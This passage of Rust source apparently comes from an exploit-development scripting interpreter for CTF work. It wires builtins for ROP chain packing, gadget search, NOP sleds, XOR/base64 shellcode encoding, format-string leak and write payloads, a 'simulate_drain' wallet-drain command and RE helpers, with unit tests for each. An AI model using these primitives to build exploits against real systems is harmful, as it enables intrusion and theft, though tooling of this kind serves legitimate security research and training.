                    "pop_rdi(): no 'pop rdi; ret' gadget found in the binary".to_string(),
                )),
                Err(e) => Some(Err(e)),
            }
        }

        // build_rop_chain([...]): pack a list of addresses (and bytes/strings)
        // into a payload. Numbers are 64-bit little-endian, the pwn default.
        "build_rop_chain" => {
            let items = match args.first() {
                Some(Value::List(list)) => list.clone(),
                _ => {
                    return Some(Err(
                        "build_rop_chain() requires a list of addresses".to_string()
                    ))
                }
            };
            let mut out: Vec<u8> = Vec::new();
            for item in items {
                match item {
                    Value::Number(n) => out.extend_from_slice(&(n as u64).to_le_bytes()),
                    Value::Bytes(bytes) => out.extend_from_slice(&bytes),
                    Value::String(text) => out.extend_from_slice(text.as_bytes()),
                    other => {
                        return Some(Err(format!(
                            "build_rop_chain() items must be addresses or bytes, got {:?}",
                            other
                        )))
                    }
                }
            }
            Some(Ok(Value::Bytes(out)))
        }

        // Not handled here: give the blockchain and RE helpers a turn, then the
        // interpreter continues its lookup.
        _ => try_blockchain_builtin(name, args, kwargs)
            .or_else(|| try_re_builtin(name, args, kwargs)),
    }
}

/// The first gadget whose instructions start with `pattern`, shortest first.
fn first_gadget(path: &str, pattern: &str) -> Result<Option<u64>, String> {
    use crate::rop::extractor::{extract_summaries_from_path, ExtractionConfig};

    let config = ExtractionConfig::default()
        .with_max_insns(8)
        .with_jop(true)
        .with_syscalls(true)
        .with_dedup(false);
    let (_, summaries) = extract_summaries_from_path(path, &config).map_err(|e| e.to_string())?;
    let needle = pattern.to_lowercase();
    Ok(summaries
        .iter()
        .filter(|g| crate::rop::semantics::gadget_starts_with(&g.instructions, &needle))
        .min_by_key(|g| (g.instructions.len(), g.address))
        .map(|g| g.address))
}

/// Read a required string argument by keyword or by position.
///
/// The keyword is the parameter's name, so a script may pass it positionally
/// or as `name(key: value)`. The value is rendered as text, matching how the
/// other builtins accept string arguments.
fn req_str(
    name: &str,
    key: &str,
    args: &[Value],
    kwargs: &HashMap<String, Value>,
    idx: usize,
) -> Result<String, String> {
    match kwargs.get(key).or_else(|| args.get(idx)) {
        Some(v) => Ok(v.to_string()),
        None => Err(format!("{}() requires {}", name, key)),
    }
}

/// Read a required whole-number argument by keyword or by position.
fn req_u64(
    name: &str,
    key: &str,
    args: &[Value],
    kwargs: &HashMap<String, Value>,
    idx: usize,
) -> Result<u64, String> {
    match kwargs.get(key).or_else(|| args.get(idx)) {
        Some(Value::Number(n)) => Ok(*n as u64),
        Some(Value::String(s)) => s
            .trim()
            .parse::<u64>()
            .map_err(|_| format!("{}() requires a whole number for {}", name, key)),
        Some(_) => Err(format!("{}() requires a whole number for {}", name, key)),
        None => Err(format!("{}() requires {}", name, key)),
    }
}

/// Build a `BlockchainCommand` from a builtin call and run its handler.
///
/// Returns `None` when `name` is not one of the blockchain builtins, so the
/// caller can keep looking. The handler's error is passed through unchanged:
/// an honest error from a command (trace_tx, scrape_etherscan, fuzz_evm) is an
/// error here, not a swallowed null.
fn try_blockchain_builtin(
    name: &str,
    args: &[Value],
    kwargs: &HashMap<String, Value>,
) -> Option<Result<Value, String>> {
    use crate::ast::BlockchainCommand;

    let cmd = match name {
        "parse_abi" => BlockchainCommand::ParseABI {
            json: match req_str(name, "json", args, kwargs, 0) {
                Ok(v) => v,
                Err(e) => return Some(Err(e)),
            },
        },
        "eth_call" => BlockchainCommand::EthCall {
            node: match req_str(name, "node", args, kwargs, 0) {
                Ok(v) => v,
                Err(e) => return Some(Err(e)),
            },
            data: match req_str(name, "data", args, kwargs, 1) {
                Ok(v) => v,
                Err(e) => return Some(Err(e)),
            },
        },
        "evm_disasm" => BlockchainCommand::EVMDisassemble {
            bytecode: match req_str(name, "bytecode", args, kwargs, 0) {
                Ok(v) => v,
                Err(e) => return Some(Err(e)),
            },
        },
        "fetch_contract" => BlockchainCommand::FetchContract {
            address: match req_str(name, "address", args, kwargs, 0) {
                Ok(v) => v,
                Err(e) => return Some(Err(e)),
            },
            api_key: match req_str(name, "api_key", args, kwargs, 1) {
                Ok(v) => v,
                Err(e) => return Some(Err(e)),
            },
        },
        "scan_reentrancy" => BlockchainCommand::ScanReentrancy {
            contract: match req_str(name, "contract", args, kwargs, 0) {
                Ok(v) => v,
                Err(e) => return Some(Err(e)),
            },
        },
        "detect_delegatecall" => BlockchainCommand::DetectDelegatecall {
            contract: match req_str(name, "contract", args, kwargs, 0) {
                Ok(v) => v,
                Err(e) => return Some(Err(e)),
            },
        },
        "check_oracle" => BlockchainCommand::CheckOracleIntegrity {
            oracle: match req_str(name, "oracle", args, kwargs, 0) {
                Ok(v) => v,
                Err(e) => return Some(Err(e)),
            },
        },
        "parse_solidity" => BlockchainCommand::ParseSolidity {
            code: match req_str(name, "code", args, kwargs, 0) {
                Ok(v) => v,
                Err(e) => return Some(Err(e)),
            },
        },
        "sourcify" => BlockchainCommand::SourcifyContract {
            address: match req_str(name, "address", args, kwargs, 0) {
                Ok(v) => v,
                Err(e) => return Some(Err(e)),
            },
        },
        "parse_events" => BlockchainCommand::ParseEvents {
            logs: match req_str(name, "logs", args, kwargs, 0) {
                Ok(v) => v,
                Err(e) => return Some(Err(e)),
            },
        },
        "trace_tx" => BlockchainCommand::TraceTx {
            tx_hash: match req_str(name, "tx_hash", args, kwargs, 0) {
                Ok(v) => v,
                Err(e) => return Some(Err(e)),
            },
        },
        "simulate_drain" => BlockchainCommand::SimulateWalletDrain {
            target: match req_str(name, "target", args, kwargs, 0) {
                Ok(v) => v,
                Err(e) => return Some(Err(e)),
            },
            token: match req_str(name, "token", args, kwargs, 1) {
                Ok(v) => v,
                Err(e) => return Some(Err(e)),
            },
            amount: match req_u64(name, "amount", args, kwargs, 2) {
                Ok(v) => v,
                Err(e) => return Some(Err(e)),
            },
        },
        "detect_mev" => BlockchainCommand::DetectMEV {
            logs: match req_str(name, "logs", args, kwargs, 0) {
                Ok(v) => v,
                Err(e) => return Some(Err(e)),
            },
        },
        "scrape_etherscan" => BlockchainCommand::ScrapeEtherscan {
            address: match req_str(name, "address", args, kwargs, 0) {
                Ok(v) => v,
                Err(e) => return Some(Err(e)),
            },
        },
        "decode_tx" => BlockchainCommand::DecodeTxInput {
            input: match req_str(name, "input", args, kwargs, 0) {
                Ok(v) => v,
                Err(e) => return Some(Err(e)),
            },
        },
        "fuzz_evm" => BlockchainCommand::FuzzEVM {
            bytecode: match req_str(name, "bytecode", args, kwargs, 0) {
                Ok(v) => v,
                Err(e) => return Some(Err(e)),
            },
            cycles: match req_u64(name, "cycles", args, kwargs, 1) {
                Ok(v) => v as u32,
                Err(e) => return Some(Err(e)),
            },
        },
        _ => return None,
    };

    Some(match crate::blockchain_tools::handle_blockchain_command(&cmd) {
        Ok(()) => Ok(Value::Null),
        Err(e) => Err(e),
    })
}

/// Build an `RECommand` from a builtin call and run its handler.
///
/// Returns `None` when `name` is not one of the RE builtins. The handler's
/// error is passed through unchanged; dotnet_disasm's honest error is an error
/// here, not a swallowed null.
fn try_re_builtin(
    name: &str,
    args: &[Value],
    kwargs: &HashMap<String, Value>,
) -> Option<Result<Value, String>> {
    use crate::ast::RECommand;

    let cmd = match name {
        "analyze_pe" => RECommand::AnalyzePE(match req_str(name, "path", args, kwargs, 0) {
            Ok(v) => v,
            Err(e) => return Some(Err(e)),
        }),
        "re_disasm" => RECommand::Disassemble(match req_str(name, "path", args, kwargs, 0) {
            Ok(v) => v,
            Err(e) => return Some(Err(e)),
        }),
        "scan_strings" => RECommand::ScanStrings(match req_str(name, "path", args, kwargs, 0) {
            Ok(v) => v,
            Err(e) => return Some(Err(e)),
        }),
        "binary_diff" => RECommand::BinaryDiff {
            file1: match req_str(name, "file1", args, kwargs, 0) {
                Ok(v) => v,
                Err(e) => return Some(Err(e)),
            },
            file2: match req_str(name, "file2", args, kwargs, 1) {
                Ok(v) => v,
                Err(e) => return Some(Err(e)),
            },
        },
        "import_hash" => RECommand::ImportHash {
            file: match req_str(name, "file", args, kwargs, 0) {
                Ok(v) => v,
                Err(e) => return Some(Err(e)),
            },
        },
        "yara_match" => RECommand::YaraMatch {
            file: match req_str(name, "file", args, kwargs, 0) {
                Ok(v) => v,
                Err(e) => return Some(Err(e)),
            },
            rule: match req_str(name, "rule", args, kwargs, 1) {
                Ok(v) => v,
                Err(e) => return Some(Err(e)),
            },
        },
        "entropy_scan" => RECommand::EntropyScan {
            file: match req_str(name, "file", args, kwargs, 0) {
                Ok(v) => v,
                Err(e) => return Some(Err(e)),
            },
        },
        "dotnet_disasm" => RECommand::DisassembleDotNet {
            assembly: match req_str(name, "assembly", args, kwargs, 0) {
                Ok(v) => v,
                Err(e) => return Some(Err(e)),
            },
        },
        "ida_bridge" => RECommand::BridgeIDA {
            script: match req_str(name, "script", args, kwargs, 0) {
                Ok(v) => v,
                Err(e) => return Some(Err(e)),
            },
            binary: match req_str(name, "binary", args, kwargs, 1) {
                Ok(v) => v,
                Err(e) => return Some(Err(e)),
            },
        },
        "dll_inject_trace" => RECommand::DLLInjectTrace {
            binary: match req_str(name, "binary", args, kwargs, 0) {
                Ok(v) => v,
                Err(e) => return Some(Err(e)),
            },
        },
        "ghidra_trace" => RECommand::GhidraBridgeTrace {
            project: match req_str(name, "project", args, kwargs, 0) {
                Ok(v) => v,
                Err(e) => return Some(Err(e)),
            },
        },
        "detect_hollowing" => RECommand::DetectHollowing {
            binary: match req_str(name, "binary", args, kwargs, 0) {
                Ok(v) => v,
                Err(e) => return Some(Err(e)),
            },
        },
        "detect_vm" => RECommand::DetectVM {
            binary: match req_str(name, "binary", args, kwargs, 0) {
                Ok(v) => v,
                Err(e) => return Some(Err(e)),
            },
        },
        "pattern_scan" => RECommand::PatternScan {
            binary: match req_str(name, "binary", args, kwargs, 0) {
                Ok(v) => v,
                Err(e) => return Some(Err(e)),
            },
            pattern: match req_str(name, "pattern", args, kwargs, 1) {
                Ok(v) => v,
                Err(e) => return Some(Err(e)),
            },
        },
        _ => return None,
    };

    Some(match crate::re_tools::handle_re_command(&cmd) {
        Ok(()) => Ok(Value::Null),
        Err(e) => Err(e),
    })
}

#[cfg(unix)]
fn open_fd(path: &str, mode: &str) -> Result<Value, String> {
    use std::ffi::CString;
    let flags = match mode {
        "r" | "rb" => libc::O_RDONLY,
        "w" | "wb" => libc::O_WRONLY | libc::O_CREAT | libc::O_TRUNC,
        "a" => libc::O_WRONLY | libc::O_CREAT | libc::O_APPEND,
        "rw" | "r+" | "w+" => libc::O_RDWR,
        other => return Err(format!("open(): unsupported mode '{}'", other)),
    };
    let c_path = CString::new(path).map_err(|_| "open(): path contains a NUL byte".to_string())?;
    let fd = unsafe { libc::open(c_path.as_ptr(), flags, 0o644) };
    if fd < 0 {
        Err(format!(
            "open({}): {}",
            path,
            std::io::Error::last_os_error()
        ))
    } else {
        Ok(Value::Number(fd as i64))
    }
}

#[cfg(not(unix))]
fn open_fd(_path: &str, _mode: &str) -> Result<Value, String> {
    Err("open() with raw file descriptors is only supported on unix targets".into())
}

#[cfg(unix)]
fn close_fd(fd: i64) -> Result<Value, String> {
    let rc = unsafe { libc::close(fd as libc::c_int) };
    if rc < 0 {
        Err(format!(
            "close({}): {}",
            fd,
            std::io::Error::last_os_error()
        ))
    } else {
        Ok(Value::Null)
    }
}

#[cfg(not(unix))]
fn close_fd(_fd: i64) -> Result<Value, String> {
    Err("close() with raw file descriptors is only supported on unix targets".into())
}

#[cfg(unix)]
fn do_ioctl(fd: i64, request: i64, arg: i64) -> Result<Value, String> {
    let rc = unsafe {
        libc::ioctl(
            fd as libc::c_int,
            request as libc::c_ulong as _,
            arg as libc::c_long,
        )
    };
    if rc < 0 {
        Err(format!(
            "ioctl(fd={}, request=0x{:x}): {}",
            fd,
            request,
            std::io::Error::last_os_error()
        ))
    } else {
        Ok(Value::Number(rc as i64))
    }
}

#[cfg(not(unix))]
fn do_ioctl(_fd: i64, _request: i64, _arg: i64) -> Result<Value, String> {
    Err("ioctl() is only supported on unix targets".into())
}

#[cfg(unix)]
fn get_uid() -> Result<Value, String> {
    Ok(Value::Number(unsafe { libc::getuid() } as i64))
}

#[cfg(not(unix))]
fn get_uid() -> Result<Value, String> {
    Err("getuid() is only supported on unix targets".into())
}

/// Convert an interpreter `Value` into a `serde_json::Value` for state export.
fn value_to_json(v: &Value) -> serde_json::Value {
    use serde_json::Value as J;
    match v {
        Value::Number(n) => J::from(*n),
        Value::String(s) => J::String(s.clone()),
        Value::List(l) => J::Array(l.iter().map(value_to_json).collect()),
        Value::Map(m) => J::Object(
            m.iter()
                .map(|(k, val)| (k.clone(), value_to_json(val)))
                .collect(),
        ),
        Value::Set(s) => J::Array(s.iter().cloned().map(J::String).collect()),
        Value::Bytes(b) => J::Array(b.iter().map(|byte| J::from(*byte)).collect()),
        Value::Null => J::Null,
        Value::Session(id) => J::Object(
            [("id".to_string(), J::from(*id)), ("type".to_string(), J::from("session"))]
                .into_iter()
                .collect(),
        ),
    }
}

#[cfg(test)]
mod tests {
    use super::*;

    // Call the dispatcher and unwrap a handled result.
    fn call(name: &str, args: &[Value], kwargs: &[(&str, Value)]) -> Value {
        let kw: HashMap<String, Value> = kwargs
            .iter()
            .map(|(k, v)| (k.to_string(), v.clone()))
            .collect();
        try_ctf_builtin(name, args, &kw)
            .unwrap_or_else(|| panic!("{} not handled", name))
            .unwrap_or_else(|e| panic!("{} returned error: {}", name, e))
    }

    fn bytes(v: &Value) -> &[u8] {
        match v {
            Value::Bytes(b) => b,
            other => panic!("expected bytes, got {:?}", other),
        }
    }

    fn string(v: &Value) -> &str {
        match v {
            Value::String(s) => s,
            other => panic!("expected string, got {:?}", other),
        }
    }

    #[test]
    fn flat_pack_packs_numbers_strings_and_bytes() {
        let items = Value::List(vec![
            Value::Number(0x4142),
            Value::String("Z".to_string()),
            Value::Bytes(vec![0xff]),
        ]);
        let out = call("flat_pack", &[items], &[]);
        // 0x4142 as a little-endian 64-bit word, then 'Z', then 0xff.
        assert_eq!(
            bytes(&out),
            &[0x42, 0x41, 0x00, 0x00, 0x00, 0x00, 0x00, 0x00, b'Z', 0xff]
        );
    }

    #[test]
    fn flat_pack_rejects_unsupported_items() {
        let items = Value::List(vec![Value::Null]);
        let kw = HashMap::new();
        let r = try_ctf_builtin("flat_pack", &[items], &kw).unwrap();
        assert!(r.is_err());
    }

    #[test]
    fn nop_sled_static_is_all_0x90() {
        let out = call("nop_sled", &[], &[("size", Value::Number(5))]);
        assert_eq!(bytes(&out), &[0x90, 0x90, 0x90, 0x90, 0x90]);
    }

    #[test]
    fn nop_sled_positional_size() {
        let out = call("nop_sled", &[Value::Number(3)], &[]);
        assert_eq!(bytes(&out), &[0x90, 0x90, 0x90]);
    }

    #[test]
    fn shellcode_encode_xor_is_pure_and_reversible() {
        let raw = vec![0x01u8, 0x02, 0x03];
        let enc = call(
            "shellcode_encode",
            &[Value::Bytes(raw.clone())],
            &[
                ("encoder", Value::String("xor".into())),
                ("key", Value::Number(0xAA)),
            ],
        );
        assert_eq!(bytes(&enc), &[0xAB, 0xA8, 0xA9]);
        // XOR with the same key round-trips back to the original bytes.
        let dec = call(
            "shellcode_encode",
            &[enc.clone()],
            &[
                ("encoder", Value::String("xor".into())),
                ("key", Value::Number(0xAA)),
            ],
        );
        assert_eq!(bytes(&dec), &raw[..]);
    }

    #[test]
    fn shellcode_encode_base64_and_url() {
        let b64 = call(
            "shellcode_encode",
            &[Value::Bytes(b"foo".to_vec())],
            &[("encoder", Value::String("base64".into()))],
        );
        assert_eq!(bytes(&b64), b"Zm9v");

        let url = call(
            "shellcode_encode",
            &[Value::Bytes(vec![0x90, 0x01])],
            &[("encoder", Value::String("url".into()))],
        );
        assert_eq!(bytes(&url), b"%90%01");
    }

    #[test]
    fn fmtstr_dump_has_labeled_slots() {
        let out = call(
            "fmtstr_dump",
            &[],
            &[("start", Value::Number(1)), ("count", Value::Number(2))],
        );
        assert_eq!(string(&out), "[1] %1$p [2] %2$p ");
    }

    #[test]
    fn fmtstr_leak_stack_builds_offset_chain() {
        let out = call("fmtstr_leak_stack", &[], &[("count", Value::Number(3))]);
        assert_eq!(string(&out), "%1$p.%2$p.%3$p.");
    }

    #[test]
    fn fmtstr_write_matches_tools_output() {
        let expect = crate::fmtstr_tools::fmtstr_write(0x601020, 0xdead, 6);
        let out = call(
            "fmtstr_write",
            &[],
            &[
                ("address", Value::Number(0x601020)),
                ("value", Value::Number(0xdead)),
                ("offset", Value::Number(6)),
            ],
        );
        assert_eq!(bytes(&out), &expect[..]);
    }

    #[test]
    fn fmtstr_payload_matches_builder_and_parses_hex_keys() {
        // Value chosen with non-decreasing little-endian bytes so the builder's
        // monotonic %c accumulation succeeds (0x01, 0x02, ... 0x08).
        let value: u64 = 0x0807_0605_0403_0201;
        let expect = crate::format_string::create_format_string_payload(
            6,
            vec![(0x601020u64, value)],
            crate::format_string::Architecture::X64,
        )
        .unwrap();

        let mut writes = HashMap::new();
        writes.insert("0x601020".to_string(), Value::Number(value as i64));
        let out = call(
            "fmtstr_payload",
            &[],
            &[("offset", Value::Number(6)), ("writes", Value::Map(writes))],
        );
        assert_eq!(bytes(&out), &expect[..]);
    }

    #[test]
    fn build_leak_payload_pads_then_leaks() {
        let out = call(
            "build_leak_payload",
            &[],
            &[
                ("binary", Value::String("./t".into())),
                ("offset", Value::Number(4)),
            ],
        );
        let b = bytes(&out);
        assert_eq!(&b[..4], b"AAAA");
        assert_eq!(&b[4..9], b"%1$p.");
    }

    #[test]
    fn chain_store_then_get_round_trips() {
        let mut chain = HashMap::new();
        chain.insert("steps".to_string(), Value::List(vec![]));
        let stored = call(
            "chain_store",
            &[
                Value::Map(chain),
                Value::String("libc".into()),
                Value::Number(0x1234),
            ],
            &[],
        );
        let got = call("chain_get", &[stored, Value::String("libc".into())], &[]);
        assert_eq!(got, Value::Number(0x1234));
    }

    #[test]
    fn chain_rewind_truncates_to_checkpoint_depth() {
        // Build a chain with two logged steps.
        let mut chain = HashMap::new();
        chain.insert("steps".to_string(), Value::List(vec![]));
        let c1 = call(
            "chain_store",
            &[
                Value::Map(chain),
                Value::String("a".into()),
                Value::Number(1),
            ],
            &[],
        );
        // Checkpoint at depth 1, then add a second step.
        let cp = call(
            "chain_checkpoint",
            &[c1.clone(), Value::String("cp".into())],
            &[],
        );
        let c2 = call(
            "chain_store",
            &[c1, Value::String("b".into()), Value::Number(2)],
            &[],
        );
        let rewound = call("chain_rewind", &[c2, cp], &[]);
        if let Value::Map(m) = &rewound {
            if let Some(Value::List(steps)) = m.get("steps") {
                assert_eq!(steps.len(), 1);
            } else {
                panic!("steps missing");
            }
        } else {
            panic!("expected map");
        }
    }

    // Call the dispatcher and keep the raw result, so a test can assert on an
    // expected error instead of unwrapping it away.
    fn call_raw(name: &str, args: &[Value], kwargs: &[(&str, Value)]) -> Result<Value, String> {
        let kw: HashMap<String, Value> = kwargs
            .iter()
            .map(|(k, v)| (k.to_string(), v.clone()))
            .collect();
        try_ctf_builtin(name, args, &kw).unwrap_or_else(|| panic!("{} not handled", name))
    }

    #[test]
    fn blockchain_builtins_require_their_arguments() {
        let err = call_raw("parse_abi", &[], &[]).unwrap_err();
        assert!(err.contains("requires json"), "{}", err);
        let err = call_raw(
            "eth_call",
            &[Value::String("node".into())],
            &[],
        )
        .unwrap_err();
        assert!(err.contains("requires data"), "{}", err);
        let err = call_raw(
            "simulate_drain",
            &[Value::String("a".into()), Value::String("b".into())],
            &[],
        )
        .unwrap_err();
        assert!(err.contains("requires amount"), "{}", err);
        let err = call_raw(
            "fuzz_evm",
            &[Value::String("0x".into())],
            &[],
        )
        .unwrap_err();
        assert!(err.contains("requires cycles"), "{}", err);
    }

    #[test]
    fn re_builtins_require_their_arguments() {
        let err = call_raw("analyze_pe", &[], &[]).unwrap_err();
        assert!(err.contains("requires path"), "{}", err);
        let err = call_raw(
            "binary_diff",
            &[Value::String("a".into())],
            &[],
        )
        .unwrap_err();
        assert!(err.contains("requires file2"), "{}", err);
        let err = call_raw(
            "yara_match",
            &[Value::String("f".into())],
            &[],
        )
        .unwrap_err();
        assert!(err.contains("requires rule"), "{}", err);
        let err = call_raw(
            "pattern_scan",
            &[Value::String("b".into())],
            &[],
        )
        .unwrap_err();
        assert!(err.contains("requires pattern"), "{}", err);
    }

    #[test]
    fn decode_tx_decodes_a_known_selector_without_panicking() {
        let out = call_raw(
            "decode_tx",
            &[Value::String("0xa9059cbb00000000".into())],
            &[],
        );
        assert_eq!(out, Ok(Value::Null));
    }

    #[test]
    fn analyze_pe_missing_file_is_a_clean_error() {
        let err = call_raw(
            "analyze_pe",
            &[Value::String("./no_such_file_here.exe".into())],
            &[],
        )
        .unwrap_err();
        assert!(!err.is_empty());
    }

    #[test]
    fn honest_errors_are_propagated_not_swallowed() {
        let err = call_raw(
            "trace_tx",
            &[Value::String("0x0000".into())],
            &[],
        )
        .unwrap_err();
        assert!(err.contains("not implemented"), "{}", err);
        let err = call_raw(
            "scrape_etherscan",
            &[Value::String("0x0000".into())],
            &[],
        )
        .unwrap_err();
        assert!(err.contains("not implemented"), "{}", err);
        let err = call_raw(
            "fuzz_evm",
            &[Value::String("0x6000".into()), Value::Number(10)],
            &[],
        )
        .unwrap_err();
        assert!(err.contains("not implemented"), "{}", err);
        let err = call_raw(
            "dotnet_disasm",
            &[Value::String("./no_such.dll".into())],
            &[],
        )
        .unwrap_err();
        assert!(err.contains("no such file"), "{}", err);
    }

    #[test]
    fn print_only_stubs_return_null() {
        assert_eq!(
            call_raw("dll_inject_trace", &[Value::String("./x.exe".into())], &[]),
            Ok(Value::Null)
        );
        assert_eq!(
            call_raw("ghidra_trace", &[Value::String("./proj".into())], &[]),
            Ok(Value::Null)
        );
        assert_eq!(
            call_raw("detect_hollowing", &[Value::String("./x.exe".into())], &[]),
            Ok(Value::Null)
        );
        assert_eq!(
            call_raw("detect_vm", &[Value::String("./x.exe".into())], &[]),
            Ok(Value::Null)
        );
        assert_eq!(
            call_raw(
                "pattern_scan",
                &[Value::String("./x.exe".into()), Value::String("48".into())],
                &[],
            ),
            Ok(Value::Null)
        );
    }
}
